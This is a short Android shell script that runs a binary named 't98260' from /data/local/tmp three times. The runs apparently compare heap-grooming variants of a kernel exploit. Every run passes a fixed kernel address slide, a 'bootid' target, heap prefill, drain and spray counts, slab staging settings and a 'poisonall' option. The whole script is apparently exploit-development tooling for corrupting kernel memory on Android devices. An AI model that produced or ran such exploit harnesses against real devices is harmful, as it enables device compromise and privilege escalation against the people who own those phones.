#!/system/bin/sh
cd /data/local/tmp
echo "=== A: no anon pages"
timeout 60 ./t98260 --slide 0x2738880000 --target bootid --prefill 14000 --drain 20000 \
    --pushers 90 --msf-pre 2000 --msf-slabs 100 --msf-stages 4 --msf-stage-ms 20 \
    --spray 0 --poisonall --rounds 1 2>&1 | tail -3
echo "rcA=$?"
echo "=== B: small msf, some anon"
timeout 60 ./t98260 --slide 0x2738880000 --target bootid --prefill 14000 --drain 20000 \
    --pushers 90 --msf-pre 100 --msf-slabs 10 --msf-stages 4 --msf-stage-ms 20 \
    --spray 800 --poisonall --rounds 1 2>&1 | tail -3
echo "rcB=$?"
echo "=== C: no drain pool, as before"
timeout 60 ./t98260 --slide 0x2738880000 --target bootid --prefill 14000 \
    --pushers 90 --msf-pre 2000 --msf-slabs 100 --msf-stages 4 --msf-stage-ms 20 \
    --spray 2000 --poisonall --rounds 1 2>&1 | tail -3
echo "rcC=$?"
